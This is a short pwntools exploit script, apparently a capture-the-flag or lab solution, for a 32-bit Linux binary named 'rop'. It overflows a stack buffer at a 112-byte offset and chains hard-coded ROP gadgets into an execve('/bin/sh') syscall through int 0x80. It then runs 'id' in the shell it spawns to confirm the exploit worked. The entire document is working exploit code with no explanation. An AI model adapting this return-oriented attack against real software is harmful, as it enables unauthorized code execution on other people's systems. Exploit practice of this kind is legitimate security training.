#!/usr/bin/env python3
from pwn import *
import time

context(arch="i386", os="linux", log_level="info")

OFFSET = 112
POP_EAX = 0x080BB196
POP_EDX_ECX_EBX = 0x0806EB90
INT_0X80 = 0x08049421
BIN_SH = 0x080BE408

payload = b"A" * OFFSET
payload += p32(POP_EAX) + p32(11)
payload += p32(POP_EDX_ECX_EBX) + p32(0) + p32(0) + p32(BIN_SH)
payload += p32(INT_0X80)

p = process("../run/rop")
p.recvuntil(b"do?")
p.sendline(payload)
time.sleep(0.8)
p.sendline(b"echo RET2SYSCALL_OK; id; exit")
print(p.recvall(timeout=3).decode(errors="replace"))
